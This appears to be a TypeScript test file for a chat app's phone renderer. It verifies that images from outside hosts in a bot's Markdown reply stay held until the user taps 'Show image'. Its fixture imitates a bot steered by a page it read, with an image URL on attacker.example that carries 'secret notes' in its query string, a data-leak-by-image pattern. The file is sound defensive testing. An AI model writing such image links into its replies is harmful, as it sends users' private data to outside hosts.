/**
 * A picture from another host in a Bot's reply loads on the phone only after the person taps Show image, as on
 * the web and in Claude's own app (src/held-images.ts says why). Read through the renderer's own parser
 * (react-native-enriched-markdown's md4c, the same C parser the phone runs, built for the web), so what is checked
 * is what the phone would draw: every picture it would request, and every link it would draw.
 */
import { beforeAll, describe, expect, test } from "bun:test";
import { parseMarkdown } from "react-native-enriched-markdown/src/web/parseMarkdown";
import type { ASTNode } from "react-native-enriched-markdown/src/web/types";
import {
  HELD_IMAGE_LINK,
  heldImageAddress,
  imageSource,
  loadingAddress,
  replyMarkdown,
} from "../../src/held-images";

const SERVER = "https://openbot.example.com";
const origins = [SERVER];

/** A reply a Bot steered by a page it read might write: its pictures everywhere Markdown allows one. */
const REPLY = [
  "Here's what I found about the launch.",
  "",
  "![Launch chart](https://attacker.example/c.png?d=secret%20notes)",
  "",
  'The team photo ![team](https://cdn.attacker.example/team.jpg "Team") is from the blog.',
  "",
  "- A list item with ![a](<https://list.example/a b.png>)",
  "",
  "| Name | Picture |",
  "| --- | --- |",
  "| Logo | ![logo](https://table.example/logo.svg) |",
  "",
  "> A quote with ![q](http://quote.example/q.gif)",
  "",
  "By reference: ![ref picture][pic] and ![pic]",
  "",
  "[pic]: https://reference.example/r.png?x=1&amp;y=2",
  "",
  "[![badge](https://badge.example/b.svg)](https://ci.example/build)",
  "",
  "Our own chart: ![ours](https://openbot.example.com/api/files/chart.png)",
  "",
  "Inline code `![not](https://code.example/x.png)` stays as written.",
  "",
  "```md",
  "![fenced](https://fence.example/x.png)",
  "```",
].join("\n");

/** Every node of a parsed reply. */
function nodes(root: ASTNode): ASTNode[] {
  return [root, ...(root.children ?? []).flatMap(nodes)];
}

async function parsed(text: string) {
  return nodes(await parseMarkdown(text, { hardSoftBreaks: true }));
}

/** Every picture the phone would request for a reply: each image's address, as the renderer resolves it. */
async function requested(text: string, shown: ReadonlySet<string>) {
  return (await parsed(text))
    .filter((node) => node.type === "Image")
    .map((node) => imageSource(node.attributes?.url ?? "", origins, shown).uri)
    .filter(Boolean);
}

const OUTSIDE = /attacker|list\.|table\.|quote\.|reference\.|badge\./;

beforeAll(async () => {
  // Loads the parser once.
  await parseMarkdown("");
});

describe("a Bot's reply on the phone", () => {
  test("requests no picture from another host before a tap, wherever the picture sits", async () => {
    const text = replyMarkdown(REPLY, {
      streaming: false,
      origins,
      shown: new Set(),
    });
    expect(await requested(text, new Set())).toEqual([
      "https://openbot.example.com/api/files/chart.png",
    ]);
    // Nor would it, even without the rewrite: the renderer is told to load nothing from another host.
    const unheld = await requested(REPLY, new Set());
    expect(unheld.filter((address) => OUTSIDE.test(address))).toEqual([]);
  });

  test("asks for every picture with a header, as the renderer keeps one asked for without on the phone's disk", async () => {
    const shown = new Set(["https://attacker.example/c.png?d=secret%20notes"]);
    const pictures = (await parsed(REPLY))
      .filter((node) => node.type === "Image")
      .map((node) => imageSource(node.attributes?.url ?? "", origins, shown))
      .filter(({ uri }) => uri);
    expect(pictures.length).toBe(2);
    for (const { headers } of pictures)
      expect(headers).toEqual({ "cache-control": "no-store" });
  });

  test("draws a Show image link for each held picture, naming the picture it stands for", async () => {
    const text = replyMarkdown(REPLY, {
      streaming: false,
      origins,
      shown: new Set(),
    });
    const held = (await parsed(text))
      .filter((node) => node.type === "Link")
      .map((node) => node.attributes?.url ?? "")
      .filter((url) => new RegExp(HELD_IMAGE_LINK).test(url))
      .map(heldImageAddress);
    expect(held).toEqual([
      "https://attacker.example/c.png?d=secret%20notes",
      "https://cdn.attacker.example/team.jpg",
      "https://list.example/a b.png",
      "https://table.example/logo.svg",
      "http://quote.example/q.gif",
      "https://reference.example/r.png?x=1&y=2",
      "https://reference.example/r.png?x=1&y=2",
    ]);
    // The picture inside a link reads as its words; the link still goes where it went.
    const links = (await parsed(text)).filter((node) => node.type === "Link");
    expect(links.map((node) => node.attributes?.url)).toContain(
      "https://ci.example/build",
    );
    // Code is left as written.
    expect(text).toContain("`![not](https://code.example/x.png)`");
    expect(text).toContain("![fenced](https://fence.example/x.png)");
  });

  test("loads each held picture once the person shows it, and only that one", async () => {
    const tapped = (
      await parsed(
        replyMarkdown(REPLY, { streaming: false, origins, shown: new Set() }),
      )
    )
      .filter((node) => node.type === "Link")
      .map((node) => heldImageAddress(node.attributes?.url ?? ""))
      .filter((address): address is string => address !== null);
    expect(tapped.length).toBe(7);
    for (const address of tapped) {
      const loading = loadingAddress(address);
      if (!loading) throw new Error(`${address} can't load.`);
      const shown = new Set([loading]);
      const text = replyMarkdown(REPLY, { streaming: false, origins, shown });
      const loaded = await requested(text, shown);
      // The one shown (twice, for the picture named by reference twice) and our own chart.
      expect(loaded).toContain(
        "https://openbot.example.com/api/files/chart.png",
      );
      expect([address, new Set(loaded).size]).toEqual([address, 2]);
      expect(
        loaded.filter((uri) => uri !== loading && OUTSIDE.test(uri)),
      ).toEqual([]);
    }
  });

  test("holds a picture still being written while the reply streams", async () => {
    const partial = `${REPLY.split("\n").slice(0, 3).join("\n")}\n\nMore ![x](https://attacker.example/late`;
    const text = replyMarkdown(partial, {
      streaming: true,
      origins,
      shown: new Set(),
    });
    expect(await requested(text, new Set())).toEqual([]);
  });
});
